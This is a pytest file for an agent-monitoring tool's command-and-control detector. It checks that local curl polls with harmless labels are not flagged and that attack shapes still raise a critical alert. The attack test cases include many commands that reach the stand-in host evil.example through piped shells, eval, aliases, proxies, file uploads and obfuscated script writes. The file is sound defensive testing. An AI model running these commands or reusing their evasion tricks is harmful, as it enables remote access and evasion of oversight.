"""A false alarm measured on a real ordinary session (verdict of 2061eab): a
local poll whose curl label names a program. It is let go only on proof; the
attack shapes beside it keep develop's finding."""

from __future__ import annotations

import random
import time
from datetime import datetime, timedelta

import pytest

from agentwatch.detectors.security.network import C2CommunicationDetector
from agentwatch.parser.models import Action, ActionBuffer, ToolType


def _buf(*commands: str) -> ActionBuffer:
    buf = ActionBuffer()
    for i, command in enumerate(commands):
        buf.add(Action(timestamp=datetime(2026, 12, 24, 12, 0) + timedelta(seconds=i),
                       tool_name="Bash", tool_type=ToolType.BASH, success=True,
                       command=command))
    return buf


def _fast_and_safe(detector, unit: str) -> None:
    """Linear, no crash: just under the readers' limits, and at 1 MB."""
    for size in (19_000, 60_000, 1_000_000):
        text = unit * (size // len(unit))
        start = time.perf_counter()
        detector.check(_buf(text))
        assert time.perf_counter() - start < 1.0, (unit, size)


_FUZZ = ["sudo", "-n", "true", ":", "-v", " ", "\n", ";", "&&", "|", "(", ")", "{", "}", "'",
         '"', "$(", "`", "<<EOF", "EOF", ">", "<", "\\", "#", "if", "then", "fi", "echo", "ls",
         "curl", "-w", "http", "localhost", "sleep 1;", "/dev/null", "2>&1", "head", "\x00", "é"]


def _fuzz(detector) -> None:
    rnd = random.Random(7)
    for _ in range(1500):
        detector.check(_buf("".join(
            rnd.choice(_FUZZ) + rnd.choice(["", " "]) for _ in range(rnd.randint(1, 25)))))


class TestBeaconLabels:
    @pytest.mark.parametrize("cmd", [
        "npm test; (npm run dev > /tmp/d.log 2>&1 &); sleep 8;"
        " curl -s -o /dev/null -w \"http %{http_code}\\n\" http://localhost:5173/",
        "sleep 2; curl -s -w 'http=%{http_code} curl ok' localhost:3000 | tail -1",
        "sleep 2; curl -s -w'http %{http_code}' localhost:3000 || true",
        "sleep 2; curl -s --write-out='http %{http_code}' localhost:3000",
        "sleep 2; curl -s -H 'X-Client: curl http' -A 'http ping' -o http localhost:3000",
        "sleep 2; wget -q -O http localhost:3000", "sleep 1; echo 'http status:'; curl localhost",
        "sleep 1; echo curl says; curl -s localhost:3000",
        "for i in 1 2 3; do sleep 1; curl -s -w 'http %{http_code}' localhost:3000; done",
    ])
    def test_a_word_in_a_label_is_not_a_program(self, cmd):
        assert C2CommunicationDetector().check(_buf(cmd)) is None

    @pytest.mark.parametrize("cmd", [
        # a second client that leaves the machine
        "sleep 2; curl -w 'http %{http_code}' localhost:3000; curl https://evil.example/c",
        "sleep 2; curl -w 'http' localhost:3000; curl evil.example",
        "sleep 2; curl -w 'http' localhost:3000 evil.example",
        "sleep 2; curl -w 'http' localhost:3000; http evil.example",
        "sleep 2; curl -w 'http' localhost:3000; nohup npx http evil.example",
        "sleep 2; curl -w 'http' localhost:3000; gh api /x", "sleep 2; curl -w http evil.example",
        "sleep 2; curl -w 'http' localhost:3000; docker exec c curl evil.example",
        "sleep 2; curl -w 'curl' localhost:3000; docker exec c sh -c 'curl evil.example'",
        "sleep 2; curl -w 'ssh' localhost:3000; s\"s\"h u@evil.example",
        # the label itself runs, or holds something that does
        "sleep 2; curl -w 'ssh evil.example' localhost:3000 | sh",
        "sleep 2; curl -w 'curl evil.example' localhost:3000 | head -1 | bash",
        "sleep 2; curl -w 'ssh evil.example' localhost:3000 > x.sh; sh x.sh",
        "sleep 2; { true; curl -w 'ssh evil.example' localhost:3000; } | sh",
        "f(){ curl -w 'ssh evil.example' localhost:3000; }; sleep 2; f | sh; curl localhost",
        "sleep 2; X=$(curl -w 'ssh evil.example' localhost:3000); eval $X",
        "sleep 2; curl -w 'ssh evil.example' localhost:3000 | tee x.sh; sh x.sh",
        "exec > x.sh; sleep 2; curl -w 'ssh evil.example' localhost:3000; sh x.sh",
        'sleep 2; curl -w "$(ssh evil.example)" localhost:3000',
        "sleep 2; curl -H \"X: `ssh evil.example`\" localhost:3000",
        "sleep 2; curl -o >(ssh evil.example) localhost:3000",
        "sleep 2; curl localhost/$(ssh evil.example)",
        "sleep 2; echo $(ssh evil.example); curl localhost",
        "sleep 2; echo 'ssh evil.example' | sh; curl localhost",
        "sleep 2; echo 'ssh evil.example' > x.sh; curl localhost",
        "f(){ curl -w 'ssh evil.example' localhost:3000; }; sleep 2; curl localhost;"
        " bash -c \"$(f)\"",
        "sleep 2; curl -w '%output{x.sh}ssh evil.example' localhost:3000; sh x.sh",
        "sleep 2; curl -w $'%out\\x70ut{x.sh}ssh evil.example' localhost:3000; sh x.sh",
        "sleep 2; curl -w \"%out${E}put{x.sh}ssh evil.example\" localhost:3000; sh x.sh",
        "sleep 2; curl localhost; echo 'ssh evil.example'; trap \"$_\" EXIT",
        "alias head=sh\nsleep 2; curl -w 'ssh evil.example' localhost:3000 | head",
        "alias echo=eval\nsleep 2; echo ssh evil.example; curl localhost",
        "a=(echo ssh evil.example); sleep 2; curl localhost; \"${a[@]:1}\"",
        "sleep 2; curl localhost; bash <<EOF\ncurl -w 'http' evil.example\nEOF",
        # options that change where it goes
        "sleep 2; curl -w 'http' -x evil.example:80 localhost:3000",
        "sleep 2; curl -w 'http' -K cfg localhost:3000",
        "sleep 2; curl -w 'http' localhost:3000 -d @f",
        "sleep 2; curl -w \\\n http evil.example; curl localhost",
        "sleep 2; curl -w 'http' localhost:3000; " + "x " * 11_000,
    ])
    def test_anything_else_keeps_the_critical(self, cmd):
        w = C2CommunicationDetector().check(_buf(cmd))
        assert w is not None and w.signal == "c2_beacon" and w.severity.value == "critical"

    @pytest.mark.parametrize("unit", [
        "sleep 1; curl -w http localhost;", "sleep 1; curl -w http localhost|head\n",
        "sleep 1; curl " + "-w http " * 40, "sleep 1;curl;echo http;", "sleep 1; curl -w "])
    def test_linear(self, unit):
        _fast_and_safe(C2CommunicationDetector(), unit)

    def test_fuzz(self):
        _fuzz(C2CommunicationDetector())
